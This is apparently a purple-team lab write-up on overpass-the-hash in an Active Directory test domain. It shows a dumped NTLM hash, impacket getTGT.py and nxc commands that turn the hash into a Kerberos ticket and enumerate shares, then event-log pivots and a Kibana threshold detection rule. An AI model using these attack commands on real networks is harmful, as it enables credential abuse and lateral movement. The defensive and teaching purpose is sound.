---
title: "Overpass the Hash"
date: 2026-12-12
weight: 1
aliases:
  - /security-operations/overpass-the-hash-investigation/
  - /detection-engineering/overpass-the-hash-detection/
---

**Using a stolen NTLM hashes to authenticate via kerberos**

## Red Team

```
potam.local\khoi:1602:aad3b435b51404eeaad3b435b51404ee:aa5231514e716b21feeba2cd73290506:::
```

```
getTGT.py potam.local/khoi -hashes :aa5231514e716b21feeba2cd73290506 -dc-ip 192.168.0.178
export KRB5CCNAME=khoi.ccache
```

![klist showing the TGT for khoi](images/klist-tgt.webp)

```
export KRB5CCNAME=/home/kali/DC_Sync/khoi.ccache
nxc smb dc1.potam.local -k --use-kcache --shares
```

![nxc share enumeration against dc1](images/nxc-dc1-shares.webp)

```
nxc smb desktop-sworley.potam.local -k --use-kcache --shares
```

![nxc share enumeration against desktop-sworley](images/nxc-desktop-sworley-shares.webp)

## Blue Team

```
nxc smb dc1.potam.local -k --use-kcache --shares
```

![4769 service ticket for DC1$](images/dc1-4769-dc1.webp)

Based on the logs, the file share access logs have the logon session ID related to the Logon ID

Pivot off of Logon ID 0x3cd60f6

![4624 logon with Logon ID 0x3CD60F6](images/dc1-4624-logon-id.webp)

```
(event.code: "4624" and winlog.event_data.TargetLogonId: "0x3cd60f6") or (event.code: "5145" and winlog.event_data.SubjectLogonId: "0x3cd60f6")
```

![Kibana pivot on the Logon ID](images/kibana-logon-id-pivot.webp)

Similar IOCs will be seen on other devices where the red team commands are similar.

```
nxc smb desktop-sworley.potam.local -k --use-kcache --shares
```

![4769 service ticket for DESKTOP-SWORLEY$](images/dc1-4769-desktop-sworley.webp)

In this instance we did not observe additional access to file shares as none are available on the device

![4624 logon for khoi](images/desktop-sworley-4624.webp)

![4769 requests for khoi in Kibana](images/kibana-4769-same-user.webp)

Same user
Various service tickets in this case desktop-sworley and dc1 computer accounts

## Detection

Decided on making the detection based off different source IPs for TGS 4769s where the user is the same.

- More heuristic than pinpoint detection

TGS requested from different source IP addresses by the same user

- Implies valid TGT
- Same user at various hosts which is likely uncommon
- Could be noisey for service or admin accounts where they may logon to various devices at one time
- Doesn't necessarily say this is overpass the hash, the initial krb auth doesn't seem to mention how pre-auth was satisfied.

### Detection Engineering

![threshold rule on 4769 grouped by user.name](images/threshold-rule.webp)

![schedule rule](images/schedule-rule.webp)

Generally I would want something like this to run every hour, but for the sake of the alert firing, im going to settle for 5 minutes.

![alerts fired](images/alerts-fired.webp)

![TGS requests for khoi from multiple source IPs](images/tgs-multiple-source-ips.webp)
